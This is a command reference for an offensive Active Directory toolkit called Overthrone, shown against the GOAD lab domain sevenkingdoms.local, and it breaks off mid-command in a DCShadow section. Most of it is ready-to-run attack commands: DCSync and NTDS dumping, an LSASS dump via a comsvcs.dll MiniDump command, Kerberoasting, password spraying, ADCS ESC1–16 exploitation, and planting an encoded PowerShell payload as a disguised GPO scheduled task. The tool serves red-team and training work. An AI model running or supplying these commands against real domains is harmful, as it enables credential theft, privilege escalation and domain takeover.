# Overthrone v0.6.0 - Complete Command Reference

> Real usage examples for every command across all 9 crates.
> Tested against GOAD-Light (WS2019 DCs) — `sevenkingdoms.local` (192.168.57.10)
> GOAD (Game of Active Directory) was originally created in 2019 by TotoRabann.

Every command works as both `overthrone <cmd>` and `ovt <cmd>`. We use `ovt` because life is short and keystrokes are precious.

---

## Table of Contents

### 🔧 Global & Auth
- [Global Flags](#global-flags)
- [Auth & Credential Options](#auth--credential-options)

### 🔍 Phase 1: Recon & Enumeration
- [Core Enumeration (`ovt enum`)](#core-enumeration-ovt-enum)
- [LDAP Client (`ovt ldap`)](#ldap-client-ovt-ldap)
- [ADWS / WS-Trust Client (`ovt adws`)](#adws--ws-trust-client-ovt-adws)
- [RPC Client (`ovt rpc`)](#rpc-client-ovt-rpc)
- [Scan (`ovt scan`)](#scan-ovt-scan)
- [Reaper Assessment (`ovt reaper`)](#reaper-assessment-ovt-reaper)
- [PowerView (`ovt powerview`)](#powerview-ovt-powerview)
- [Snaffler (`ovt snaffler`)](#snaffler-ovt-snaffler)
- [GUID Resolver (`ovt guid`)](#guid-resolver-ovt-guid)
- [BloodHound Integration (`ovt bloodhound`)](#bloodhound-integration-ovt-bloodhound)
- [Attack Graph Engine (`ovt graph`)](#attack-graph-engine-ovt-graph)

### 🔑 Phase 2: Credential Access
- [Kerberos Operations (`ovt kerberos`)](#kerberos-operations-ovt-kerberos)
- [Password Spray (`ovt spray`)](#password-spray-ovt-spray)
- [Credential Dumping (`ovt dump`)](#credential-dumping-ovt-dump)
- [Offline Secrets (`ovt secrets`)](#offline-secrets-ovt-secrets)
- [Crack Hash Cracking (`ovt crack`)](#crack-hash-cracking-ovt-crack)
- [GPP Decryption (`ovt gpp`)](#gpp-decryption-ovt-gpp)
- [LAPS (`ovt laps`)](#laps-ovt-laps)
- [RID Cycling (`ovt rid`)](#rid-cycling-ovt-rid)

### 🚀 Phase 3: Lateral Movement
- [Remote Execution (`ovt exec`)](#remote-execution-ovt-exec)
- [Interactive Remote Shell (`ovt shell`)](#interactive-remote-shell-ovt-shell)
- [NXC Host Checker (`ovt nxc`)](#nxc-host-checker-ovt-nxc)
- [SMB Operations (`ovt smb`)](#smb-operations-ovt-smb)
- [Move Lateral Movement (`ovt move`)](#move-lateral-movement-ovt-move)
- [MSSQL Operations (`ovt mssql`)](#mssql-operations-ovt-mssql)
- [SCCM Abuse (`ovt sccm`)](#sccm-abuse-ovt-sccm)

### 👑 Phase 4: Privilege Escalation & Persistence
- [ADCS Exploitation (`ovt adcs`)](#adcs-exploitation-ovt-adcs)
- [ZeroLogon (`ovt zerologon`)](#zerologon-ovt-zerologon)
- [PrintNightmare (`ovt printnightmare`)](#printnightmare-ovt-printnightmare)
- [Forge Ticket Forging (`ovt forge`)](#forge-ticket-forging-ovt-forge)
- [Shadow Credentials (`ovt shadow`)](#shadow-credentials-ovt-shadow)
- [DCShadow Rogue DC Push (`ovt dcshadow`)](#dcshadow-rogue-dc-push-ovt-dcshadow)
- [Local Credential Dumpers (`ovt local-creds`)](#local-credential-dumpers-ovt-local-creds)
- [Sherlock Vuln Enumeration (`ovt sherlock`)](#sherlock-vuln-enumeration-ovt-sherlock)
- [LSASS Dump (`ovt dump-lsass`)](#lsass-dump-ovt-dump-lsass)
- [Event Log Operations (`ovt events`)](#event-log-operations-ovt-events)
- [Credential Guard Check (`ovt cg`)](#credential-guard-check-ovt-cg)
- [EDR Assessment & Evasion (`ovt edr`)](#edr-assessment--evasion-ovt-edr)
- [Wi-Fi Credential Extraction (`ovt wifi`)](#wi-fi-credential-extraction-ovt-wifi)
- [ACL/DACL Abuse (`ovt acl`)](#acldacl-abuse-ovt-acl)
- [GPO Abuse (`ovt gpo`)](#gpo-abuse-ovt-gpo)

### 🔄 Phase 5: Relay & Coercion
- [Relay & Coercion (`ovt ntlm`)](#relay--coercion-ovt-ntlm)

### 📊 Phase 6: Analysis & Visualization
- [TUI Viewer (`ovt tui`)](#tui-viewer-ovt-tui)
- [Viewer Server (`ovt viewer`)](#viewer-server-ovt-viewer)

### ⚙️ Phase 7: Infrastructure & Management
- [Session Management (`ovt session`)](#session-management-ovt-session)
- [Configuration (`ovt config`)](#configuration-ovt-config)
- [Interactive Shell REPL (`ovt shell`)](#interactive-shell-repl-ovt-shell)
- [Built-in Module System (`ovt module`)](#built-in-module-system-ovt-module)
- [Plugin System (`ovt plugin`)](#plugin-system-ovt-plugin)
- [Engagement Reporting (`ovt report`)](#engagement-reporting-ovt-report)
- [Environment Diagnostics (`ovt doctor`)](#environment-diagnostics-ovt-doctor)
- [Shell Tab Completion (`ovt completions`)](#shell-tab-completion-ovt-completions)
- [C2 Integration (`ovt c2`)](#c2-integration-ovt-c2)
- [Azure Operations (`ovt azure`)](#azure-operations-ovt-azure)

### 📖 Reference
- [Common Workflows](#common-workflows)
- [CVE Exploit Quick Reference](#cve-exploit-quick-reference)
- [Quick Reference Card](#quick-reference-card)
- [VulnAD Quick-Start](#vulnad-quick-start)
- [Scenario Playbook (`ovt playbook`)](#scenario-playbook-ovt-playbook)

---

## Global Flags

These flags apply to most subcommands:

```bash
# Credential sources
-H, --dc-host <IP>              # Domain controller IP (env: OT_DC_HOST)
-d, --domain <FQDN>             # Domain name (env: OT_DOMAIN)
-u, --username <USER>           # Username (env: OT_USERNAME)
-p, --password <PASS>           # Password (env: OT_PASSWORD)
    --nt-hash <HASH>            # NTLM hash for PtH (env: OT_NT_HASH)
    --ticket <FILE>             # Kerberos ticket file (env: KRB5CCNAME)
-A, --auth-method <METHOD>      # password|hash|ticket (default: password)
-U, --user-list <FILE>          # File with usernames (one per line)
-P, --pass-list <FILE>          # File with passwords (one per line)
    --user-pass-list <FILE>     # File with user:pass or user:ntlm_hash pairs
    --ldaps                     # Use LDAP over SSL (port 636)

# Wordlist Configuration
    OT_SECLISTS_DIR              # Path to SecLists root directory
    OT_WORDLIST_DIR              # Path to custom wordlist directory

# Output
    --output-format <FMT>       # text|json|csv (default: text)
    --json-log                  # Structured JSON logging to stdout
-O, --outfile <FILE>            # Write output to file
    --dry-run                   # Validate without executing

# General
-v, --verbose                   # Increase verbosity (repeatable: -v info, -vv debug, -vvv trace)
```

---

## Core Enumeration (`ovt enum`)

Enumerate specific AD object types without running the full reaper engine.

```bash
# Pre-authentication discovery (no creds needed)
ovt enum pre -H 192.168.57.10 -d sevenkingdoms.local

# Null-session enumeration (no creds)
ovt enum null-session -H 192.168.57.10 -d sevenkingdoms.local

# Anonymous LDAP bind check
ovt enum anonymous -H 192.168.57.10 -d sevenkingdoms.local

# Full user enumeration
ovt enum users -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant

# Full computer enumeration
ovt enum computers -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant

# Full group enumeration
ovt enum groups -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant

# Trust enumeration
ovt enum trusts -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant

# SPN enumeration (find kerberoastable accounts)
ovt enum spns -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant

# AS-REP roastable user enumeration
ovt enum asrep -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant

# Delegation enumeration
ovt enum delegations -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant

# GPO enumeration
ovt enum gpos -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant

# LAPS enumeration
ovt enum laps -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant

# Password policy enumeration
ovt enum policy -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant

# Full enumeration (all of the above)
ovt enum all -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant

# With filters
ovt enum users -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant --filter "admin"
ovt enum users -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant --include-disabled

# Enumeration audit checklist - full coverage report
ovt enum audit -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant
```

| Flag | Default | What it does |
|---|---|---|
| `--filter` | | LDAP filter string to narrow results |
| `--include-disabled` | `false` | Include disabled accounts |

| Target | What it finds |
|---|---|
| `pre` | No-credential AD service triage (Kerberos, LDAP, SMB, RPC, GC, RDP, WinRM, ADWS ports) |
| `anonymous` | Anonymous LDAP bind + RootDSE attributes |
| `null-session` | Null-session RID cycling (default RID range 500-1100) |
| `users` | All domain users |
| `computers` | All machine accounts |
| `groups` | Groups and memberships |
| `trusts` | Domain trusts |
| `spns` | Kerberoastable service accounts |
| `asrep` | AS-REP roastable accounts |
| `delegations` | Constrained, unconstrained, RBCD |
| `gpos` | Group Policy Objects |
| `laps` | LAPS-readable secrets |
| `policy` | Password and domain policy |
| `audit` | Full enumeration coverage checklist in one command |
| `all` | Everything above |

---

## LDAP Client (`ovt ldap`)

Alias: `ovt ldapsearch`.

Raw LDAP operations similar to `ldapsearch`. Works against any AD/LDAP server including WS2022/2025 with anonymous bind disabled.

```bash
# Query RootDSE (no creds needed)
ovt ldap rootdse -t 192.168.57.10

# Raw LDAP search with filter
ovt ldap search -t 192.168.57.10 -f "(objectClass=user)" -b "DC=sevenkingdoms,DC=local" \
  -d sevenkingdoms.local -u vagrant -p vagrant

# Enumerate users (ldapsearch-style)
ovt ldap enum-users -t 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant

# Enumerate computers
ovt ldap enum-computers -t 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant

# Enumerate groups
ovt ldap enum-groups -t 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant

# Enumerate trusts
ovt ldap enum-trusts -t 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant

# LDAP WhoAmI (connection state)
ovt ldap whoami -t 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant

# Use LDAPS (port 636)
ovt ldap rootdse -t 192.168.57.10 --ldaps
```

| Subcommand | Flags | What it does |
|---|---|---|
| `rootdse` | `-t`/`--target` (required), `--ldaps` | Query RootDSE without credentials |
| `search` | `-t` (required), `-b` (base DN), `-f` (filter), `-a` (attrs), `--verbose`, `--ldaps` | Raw LDAP search |
| `whoami` | `-t` (required), `--ldaps` | Report LDAP binding state |
| `enum-users` | `-t` (required), `--ldaps` | Enumerate domain users |
| `enum-computers` | `-t` (required), `--ldaps` | Enumerate domain computers |
| `enum-groups` | `-t` (required), `--ldaps` | Enumerate domain groups |
| `enum-trusts` | `-t` (required), `--ldaps` | Enumerate domain trusts |

---

## ADWS / WS-Trust Client (`ovt adws`)

Active Directory Web Services enumeration over TCP 9389 using WS-Trust
(NTLM BinaryExchange). Works where plain LDAP is hardened: signed-bind
enforcement, LDAPS-only policies, and ADWS-port-only ACLs still leave 9389
open for software-installed endpoints with NTLM auth (Impacket
`soaphound`/ADWS parity).

```bash
# Enumerate users over ADWS (default filter (&(objectClass=user)))
ovt adws enum -t kingslanding.sevenkingdoms.local -D sevenkingdoms.local --username vagrant --hash a1b2c3d4e5f6a7b8c9d0e1f2a3b4c5d6

# Enumerate computers
ovt adws search -t kingslanding.sevenkingdoms.local -D sevenkingdoms.local --username vagrant --hash <32hex> --filter "(objectClass=computer)"

# Arbitrary ldap-style filter, JSON out (jq-friendly), custom page size
ovt adws search -t <dc> -D <domain> --username <user> --hash <32hex> --filter "(&(sAMAccountType=805306368)(adminCount=1))" --max-elements 500 --json
```

| Flag | Default | What it does |
|---|---|---|
| `-t, --dc` | required | DC hostname/IP (ADWS on TCP 9389) |
| `-D, --domain` | required | NetBIOS/FQDN domain |
| `--username` | required | Username |
| `--hash` | required | NT hash (32-hex, or LM:NT form) |
| `-f, --filter` | `(objectClass=user)` / `(objectClass=*)` | LDAP-style filter for wsen:Filter |
| `--max-elements` | 100 | Elements per Pull page |
| `--json` | off | Emit JSON instead of a rendered table |

Aliases: `ovt adws` ⇄ `ovt wsman` (top-level alias). Playbook cross-ref:
`ovt adws enum` doubles as the hardened-DC step in the `recon` recipe.

---

## RPC Client (`ovt rpc`)

Alias: `ovt rpcclient`.

rpcclient-style MS-RPC operations over `\IPC$` named pipes. All operations honour domain rules (SAMR requires authenticated sessions on WS2022/2025).

```bash
# Server info (SRVSVC NetrServerGetInfo)
ovt rpc srvinfo -t 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant

# Enumerate shares (SRVSVC NetrShareEnumAll)
ovt rpc netshareenum -t 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant

# Enumerate domain users with RIDs (SAMR)
ovt rpc enumdomusers -t 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant

# Enumerate domain groups with RIDs (SAMR)
ovt rpc enumdomgroups -t 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant

# Resolve account names to RIDs (SAMR LookupNames)
ovt rpc lookupnames -t 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant \
  --names Administrator,krbtgt,vagrant

# Resolve RIDs to account names (SAMR LookupIds)
ovt rpc lookuprids -t 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant \
  --rids 500,501,502,1000,1101,1102

# LSA domain info (domain name, SID, DNS info)
ovt rpc lsaenumsid -t 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant

# Create a domain user: SamrCreateUser2InDomain (opnum 50) + password write
ovt rpc createdomuser -t 192.168.57.10 --username testuser --password 'Pass123!' \
  -d sevenkingdoms.local -u vagrant -p vagrant

# Delete a domain user by RID: SamrOpenUser + SamrDeleteUser (opnum 35)
ovt rpc deletedomuser -t 192.168.57.10 --rid 0x400 -d sevenkingdoms.local -u vagrant -p vagrant

# Null session enumeration
ovt rpc srvinfo -t 192.168.57.10 --null-session
ovt rpc netshareenum -t 192.168.57.10 --null-session
```

| Subcommand | Flags | What it does |
|---|---|---|
| `srvinfo` | `-t` (required), `--null-session` | SRVSVC NetrServerGetInfo -- server name, OS build |
| `netshareenum` | `-t` (required), `--null-session` | SRVSVC NetrShareEnumAll -- all shares |
| `enumdomusers` | `-t` (required), `--max`, `--null-session` | SAMR EnumerateUsersInDomain |
| `enumdomgroups` | `-t` (required), `--max`, `--null-session` | SAMR EnumerateGroupsInDomain |
| `lookupnames` | `-t` (required), `--names` (comma-sep), `--null-session` | SAMR LookupNames -- name -> RID |
| `lookuprids` | `-t` (required), `--rids` (comma-sep), `--null-session` | SAMR LookupIds -- RID -> name |
| `lsaenumsid` | `-t` (required), `--null-session` | LSARPC QueryInfoPolicy -- domain SID |
| `createdomuser` | `-t` (required), `--username`, `--password` | SAMR `SamrCreateUser2InDomain` (opnum 50), then the initial password write |
| `deletedomuser` | `-t` (required), `--rid` | SAMR `SamrOpenUser` + `SamrDeleteUser` (opnum 35) |

---

## Scan (`ovt scan`)

Port scanner with optional LDAP/SMB null-session probes. Aliases: `ovt portscan`, `ovt discovery`.

```bash
# Scan top 1000 ports on target
ovt scan --targets 192.168.57.10

# Custom port range with LDAP + SMB null-session checks
ovt scan --targets 192.168.57.10 -P 80,443,445,3389,5985 --ldap --smb

# Port scan only, skip null-session probes
ovt scan --targets 192.168.57.0/24 --no-ldap --no-smb

# SYN scan (requires root/raw sockets)
ovt scan --targets 192.168.57.0/24 --scan-type syn

# ACK scan (firewall rule mapping)
ovt scan --targets 192.168.57.0/24 --scan-type ack
```

| Flag | Default | What it does |
|---|---|---|
| `--targets`, `-t` | required | Target hosts (IP, CIDR, or range) |
| `--ports`, `-P` | `top1000` | Port range: `80,443`, `1-65535`, or `top1000` |
| `--scan-type`, `-T` | `connect` | `syn` (needs root), `connect`, `ack` |
| `--timeout` | `1000` | Timeout in milliseconds |
| `--ldap` | `true` | Enable anonymous LDAP RootDSE probe |
| `--smb` | `true` | Enable SMB null-session share checks |
| `--no-ldap` | `false` | Skip LDAP checks |
| `--no-smb` | `false` | Skip SMB checks |

---

## Snaffler (`ovt snaffler`)

Recursively scans accessible SMB shares for high-value files.

```bash
# Snaffle all computers found in AD
ovt snaffler -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant

# Save findings to JSON
ovt snaffler -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant \
  --output-format json -O findings.json
```

| Flag | Default | What it does |
|---|---|---|
| `--page-size` | `500` | LDAP page size for computer enumeration |

---

## PowerView (`ovt powerview`)

PowerView-style granular AD enumeration. Aliases: `pv`, `power-view`.

```bash
# Get detailed GPO info
ovt powerview gpos --name "Default Domain Policy" -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant

# Get all properties for a specific user
ovt powerview users --identity "vagrant" -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant

# Find abusable ACEs for a trustee SID
ovt powerview acls --sid S-1-5-21-...-1105 -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant
```

| Subcommand | What it does |
|---|---|
| `users [--identity] [--filter] [--include-disabled]` | Enumerate users |
| `computers [--filter] [--include-disabled]` | Enumerate computers |
| `groups [--group] [--filter]` | Enumerate groups |
| `trusts` | Enumerate domain trusts |
| `spns` | Enumerate Kerberoastable SPNs |
| `asrep` | Enumerate AS-REP roastable accounts |
| `delegations` | Enumerate delegation configurations |
| `gpos [--name]` | Enumerate GPOs |
| `policy` | Enumerate password/domain policy |
| `laps [--computer]` | Read LAPS passwords |
| `acls [--sid]` | Enumerate abusable ACLs for a SID |
| `all` | Enumerate everything |

---

## GUID Resolver (`ovt guid`)

Resolve common AD control-access and attribute GUIDs.

```bash
# Resolve by right name
ovt guid resolve ForceChangePassword

# Resolve by raw GUID
ovt guid resolve 1131f6ad-9c07-11d1-f79f-00c04fc2dcd2

# List built-in mappings, optionally filtered
ovt guid list --filter replication
```

| Subcommand | What it does |
|---|---|
| `resolve <VALUE>` | Resolve a GUID, right name, or attribute name |
| `list [--filter]` | List built-in GUID mappings |

---

## Credential Dumping (`ovt dump`)

```bash
# DCSync a single user's hash
ovt dump -t 192.168.57.10 ntds --user vagrant -d sevenkingdoms.local -u vagrant -p vagrant

# DCSync all NTDS hashes (requires DRSUAPI access; `dcsync` is an alias of `ntds`)
ovt dump -t 192.168.57.10 dcsync -d sevenkingdoms.local -u vagrant -p vagrant

# NTDS.dit via VSS shadow copy + SMB @GMT read (bypasses WS2025 file-write sandbox)
# Creates a Volume Shadow Copy, reads NTDS.dit + SYSTEM directly via @GMT- path
ovt dump -t 192.168.57.10 ntds-vss -d sevenkingdoms.local -u vagrant -p vagrant

# LSASS dump via comsvcs.dll MiniDump (cross-platform minidump parsing)
# Dumps LSASS memory via SMBExec + comsvcs.dll, downloads minidump, parses in Rust
# Supports --user/--nt-hash/--kerberos for auth; extracts NTLM hashes + AES-256 keys
ovt dump -t 192.168.57.10 lsass -d sevenkingdoms.local -u vagrant -p vagrant

# SAM registry hive dump (requires local admin)
ovt dump -t 192.168.57.10 sam -d sevenkingdoms.local -u vagrant -p vagrant

# LSA secrets dump
ovt dump -t 192.168.57.10 lsa -d sevenkingdoms.local -u vagrant -p vagrant

# DCC2 cached credentials dump
ovt dump -t 192.168.57.10 dcc2 -d sevenkingdoms.local -u vagrant -p vagrant
```

| Flag | Default | What it does |
|---|---|---|
| `--target`, `-t` | required | Target host |
| `source` | (positional, required) | `sam`, `lsa`, `ntds` (alias `dcsync`), `ntds-vss`, `dcc2`, `lsass` |

**LSASS dump flow:** The `lsass` source uses SMBExec to run `rundll32.exe comsvcs.dll, MiniDump <LSASS_PID> C:\Windows\Temp\lsass.dmp full` on the target, then downloads the dump file via SMB and parses it with the built-in cross-platform minidump parser. The parser extracts NTLM hashes (NT hash, LM hash), AES-256 session keys, and usernames from the minidump memory regions. If the direct download fails (WS2025 sandbox), it falls back to creating the dump via MS-EVEN RPC (`ElfrClearLogFileW`).

**Authentication modes:** Password (`-p`), NTLM hash (`--nt-hash`), or Kerberos ticket (`--kerberos <kirbi_path>`).

---

## Kerberos Operations (`ovt kerberos`)

Aliases: `ovt krb`, `ovt roast`.

```bash
# Kerberoast (request TGS for SPN accounts)
ovt kerberos roast -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant
ovt kerberos roast --spn MSSQLSvc/kingslanding.sevenkingdoms.local:1433

# AS-REP roast (no pre-auth required)
ovt kerberos asrep-roast -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant
ovt kerberos asrep-roast --userlist users.txt

# Get TGT for a user
ovt kerberos get-tgt -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant

# Get TGS for a specific SPN
ovt kerberos get-tgs -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant --spn "MSSQLSvc/kingslanding.sevenkingdoms.local:1433"

# User enumeration via Kerberos (brute-force valid usernames)
ovt kerberos user-enum -H 192.168.57.10 -d sevenkingdoms.local --user-list users.txt
ovt kerberos user-enum -H 192.168.57.10 -d sevenkingdoms.local --use-ldap
ovt kerberos user-enum -H 192.168.57.10 -d sevenkingdoms.local \
  --userlist /usr/share/seclists/Usernames/Names/names.txt \
  --concurrency 20 --delay 100

# Describe a captured ticket (Kirbi / ccache / raw application ticket)
ovt kerberos describe --file vagrant.kirbi
# JSON output for tooling (respects the global --output-format)
ovt kerberos describe --file vagrant.kirbi --output-format json
```

| Subcommand | Flags | What it does |
|---|---|---|
| `roast` | `--spn` (optional), `--downgrade-rc4` | Kerberoast SPN accounts |
| `asrep-roast` | `--userlist`/`-U` (optional) | AS-REP roast no-preauth accounts |
| `user-enum` | `--userlist`, `--output`, `--delay`, `--concurrency`, `--use-ldap` | Zero-knowledge username enumeration (auto-discovers SecLists username wordlists) |
| `get-tgt` | | Request a TGT |
| `get-tgs` | `--spn` (required), `--impersonate` (optional), `--altservice` (optional) | Request TGS, or perform S4U impersonation with `--impersonate` |
| `describe` | `--file` (required) | Parse KIRBI/ccache/raw tickets: realm, sname, etypes, kvno, auth/start/end/renew times, validity status, TGT detection |

### Standalone Ticket Description (`ovt ticket`)

Alias: `ovt ticket` == describe a ticket file without any credentials or
network access. Same output as `ovt kerberos describe`, plus an explicit
`--format json|human` override independent of the global `--output-format`:

```bash
# Human-readable (default)
ovt ticket --ticket vagrant.kirbi

# JSON (for grep/python pipelines)
ovt ticket --ticket vagrant@CORP.LOCAL.ccache --format json
ovt ticket -t raw_apreq.bin --format human
```

| Flag | Values | What it does |
|---|---|---|
| `--ticket`/`-t` | path (required) | Kirbi, ccache, or raw AP-REQ/AP-REP bytes |
| `--format` | `human` (default), `json` | Output format override |

---

## Password Spray (`ovt spray`)

The "try one password against everyone" attack.

```bash
ovt spray -H 192.168.57.10 -d sevenkingdoms.local \
  --password 'Season2026!' --userlist users.txt --delay 1 --jitter 0

# With LDAP-backed user enumeration
ovt spray -H 192.168.57.10 -d sevenkingdoms.local \
  --password 'Season2026!' --use-ldap --concurrency 10
```

| Flag | Default | What it does |
|---|---|---|
| `--password`, `-p` | required | The password to spray |
| `--userlist`, `-U` | | File with usernames (also `--users`) |
| `--use-ldap` | `false` | Attempt LDAP-based username enumeration |
| `--delay` | `1` | Seconds between attempts |
| `--jitter` | `0` | Random extra delay |
| `--concurrency` | `10` | Concurrent authentication attempts |

---

## ADCS Exploitation (`ovt adcs`)

Alias: `ovt certify`.

```bash
# Enumerate ADCS configuration and vulnerable templates
ovt adcs enum -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant
ovt adcs enum --ca kingslanding.sevenkingdoms.local

# ESC1 -- SAN abuse (needs Enroll permission on vulnerable template)
ovt adcs esc1 --ca "192.168.57.10\SEVENKINGDOMS-CA" --template "User" --target-user "administrator" -H 192.168.57.10 -d sevenkingdoms.local -u administrator -p 'Password123!' --http

# ESC1 with HTTPS (if TLS configured)
ovt adcs esc1 --ca "192.168.57.10\SEVENKINGDOMS-CA" --template "User" --target-user "administrator" -H 192.168.57.10 -d sevenkingdoms.local -u administrator -p 'Password123!'

# ESC2 -- Any-purpose EKU template
ovt adcs esc2 --ca "192.168.57.10\SEVENKINGDOMS-CA" --template "EnrollmentAgent" -H 192.168.57.10 -d sevenkingdoms.local -u administrator -p 'Password123!' --http

# ESC3 -- Enrollment Agent certificate
ovt adcs esc3 --ca "192.168.57.10\SEVENKINGDOMS-CA" --agent-template "EnrollmentAgent" --user-template "User" --target-user "administrator" -H 192.168.57.10 -d sevenkingdoms.local -u administrator -p 'Password123!' --http

# ESC4 -- ACL abuse on certificate template (commands generated)
ovt adcs esc4 --ca "192.168.57.10\SEVENKINGDOMS-CA" --template "User" --principal "vagrant" --add-enroll

# ESC5 -- PKI ACL abuse (commands generated)
ovt adcs esc5 --ca "192.168.57.10\SEVENKINGDOMS-CA" --add-vulnerable-principal "vagrant"

# ESC6 -- EDITF_ATTRIBUTESUBJECTALTNAME2 abuse
ovt adcs esc6 --ca "192.168.57.10\SEVENKINGDOMS-CA" --template "User" --target-user "administrator" -H 192.168.57.10 -d sevenkingdoms.local -u administrator -p 'Password123!' --http

# ESC7 -- CA manager approval bypass (commands generated)
ovt adcs esc7 --ca "192.168.57.10\SEVENKINGDOMS-CA" --issue-on-behalf-of "vagrant" --template "User"

# ESC8 -- NTLM relay to ADCS Web Enrollment (commands generated)
ovt adcs esc8 --url "http://192.168.57.10/certsrv/" --target-user "administrator"

# ESC9 -- No security extension (UPN poisoning)
ovt adcs esc9 --ca "192.168.57.10\SEVENKINGDOMS-CA" --template "User" --target-user "vagrant" --victim-user "administrator" -H 192.168.57.10 -d sevenkingdoms.local -u administrator -p 'Password123!' --http

# ESC10 -- Weak certificate mapping
ovt adcs esc10 --ca "192.168.57.10\SEVENKINGDOMS-CA" --template "User" -H 192.168.57.10 -d sevenkingdoms.local -u administrator -p 'Password123!'

# ESC11 -- ICERTREQUEST RPC relay (commands generated)
ovt adcs esc11 --ca "192.168.57.10\SEVENKINGDOMS-CA" --target "192.168.57.10"

# ESC12 -- CA certificate extraction (commands generated)
ovt adcs esc12 --ca "kingslanding.sevenkingdoms.local\SEVENKINGDOMS-CA"

# ESC13 -- Template with dangerous EKU
ovt adcs esc13 --ca "192.168.57.10\SEVENKINGDOMS-CA" --template "Administrator" -H 192.168.57.10 -d sevenkingdoms.local -u administrator -p 'Password123!'

# ESC14 -- Certificate store pollution
ovt adcs esc14 --ca "192.168.57.10\SEVENKINGDOMS-CA" --template "User" -H 192.168.57.10 -d sevenkingdoms.local -u administrator -p 'Password123!'

# ESC15 -- Enrollee-supplies-subject (SAN flag) with manager approval bypass
ovt adcs esc15 --ca "192.168.57.10\SEVENKINGDOMS-CA" --template "WebServer" -H 192.168.57.10 -d sevenkingdoms.local -u administrator -p 'Password123!' --http

# ESC16 -- SAN abuse via LDAP-based template update
ovt adcs esc16 --ca "192.168.57.10\SEVENKINGDOMS-CA" --template "User" -H 192.168.57.10 -d sevenkingdoms.local -u administrator -p 'Password123!'

# Auto-scan all ESC vulnerabilities
ovt adcs auto -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant

# Generic certificate request via web enrollment
ovt adcs request --ca "192.168.57.10\SEVENKINGDOMS-CA" --template "User" -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant --http
```

---

## GPO Abuse (`ovt gpo`)

Write ImmediateTask XML to SYSVOL for code execution via Computer/User GPO.

```bash
# Enumerate all GPOs in the domain
ovt gpo enum -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant

# Write a malicious Immediate Task to a GPO (requires GPO write access)
ovt gpo write -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant `
    --gpo "{31B2F340-016D-11D2-945F-00C04FB984F9}" `
    --sysvol "\\sevenkingdoms.local\sysvol\sevenkingdoms.local\Policies\{31B2F340-016D-11D2-945F-00C04FB984F9}" `
    --command "powershell -enc <base64-encoded-payload>"

# Custom task name
ovt gpo write -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant `
    --gpo "{31B2F340-016D-11D2-945F-00C04FB984F9}" `
    --sysvol "\\sevenkingdoms.local\sysvol\sevenkingdoms.local\Policies\{31B2F340-016D-11D2-945F-00C04FB984F9}" `
    --command "whoami" --task-name "WindowsUpdate"

# Apply to User policy directory instead of Machine
ovt gpo write -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant `
    --gpo "{31B2F340-016D-11D2-945F-00C04FB984F9}" `
    --sysvol "\\sevenkingdoms.local\sysvol\sevenkingdoms.local\Policies\{31B2F340-016D-11D2-945F-00C04FB984F9}" `
    --command "whoami" --user-policy

# Remove the malicious task from a GPO
ovt gpo cleanup -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant `
    --gpo "{31B2F340-016D-11D2-945F-00C04FB984F9}" `
    --sysvol "\\sevenkingdoms.local\sysvol\sevenkingdoms.local\Policies\{31B2F340-016D-11D2-945F-00C04FB984F9}"
```

| Subcommand | Flags | What it does |
|---|---|---|
| `enum` | | Enumerate all GPOs and their links |
| `write` | `--gpo`/`-g` (required), `--sysvol` (required), `--command`/`-c` (required), `--task-name` (default: `OT-Maint`), `--user-policy` | Write ImmediateTask to SYSVOL |
| `cleanup` | `--gpo`/`-g` (required), `--sysvol` (required), `--task-name` (default: `OT-Maint`), `--user-policy` | Remove previously-written task |

---

## DCShadow Rogue DC Push (`ovt dcshadow`)

Aliases: `dc-shadow`.

Register a rogue Domain Controller and push object attribute changes via MS-DRSR replication. Requires DA-equivalent privileges against the target DC.

```bash
# Basic DCShadow against a target DC
ovt dcshadow --target-dc DC01.sevenkingdoms.local --domain sevenkingdoms.local -d sevenkingdoms.local -u vagrant -p vagrant

# Push SIDHistory attribute to a specific user
ovt dcshadow --target-dc DC01.sevenkingdoms.local --domain sevenkingdoms.local --objects '[
